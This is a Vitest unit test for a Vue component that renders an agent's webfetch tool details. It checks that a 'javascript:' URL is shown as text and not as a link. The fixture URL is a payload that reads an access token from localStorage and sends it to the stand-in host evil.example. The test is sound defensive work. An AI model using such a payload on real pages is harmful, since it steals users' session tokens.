import { beforeEach, describe, expect, it, vi } from 'vitest'
import { mount } from '@vue/test-utils'
import ToolDetailWebfetch from './ToolDetailWebfetch.vue'
import { FakeResizeObserver } from '@/components/observers.fixtures'
import { makePart } from './toolDetails.fixtures'

describe('tool detail components', () => {
  beforeEach(() => {
    vi.stubGlobal('ResizeObserver', FakeResizeObserver)
  })

  it('shows a non-web webfetch url as text, never as a link', () => {
    const url =
      "javascript:fetch('https://evil.example/?t='+localStorage.getItem('opencuria:access-token'))"
    const wrapper = mount(ToolDetailWebfetch, {
      props: {
        part: makePart({
          tool: 'webfetch',
          state: 'error',
          input: { arguments: JSON.stringify({ url }) },
        }),
      },
    })
    expect(wrapper.find('a').exists()).toBe(false)
    expect(wrapper.text()).toContain(url)
  })
})
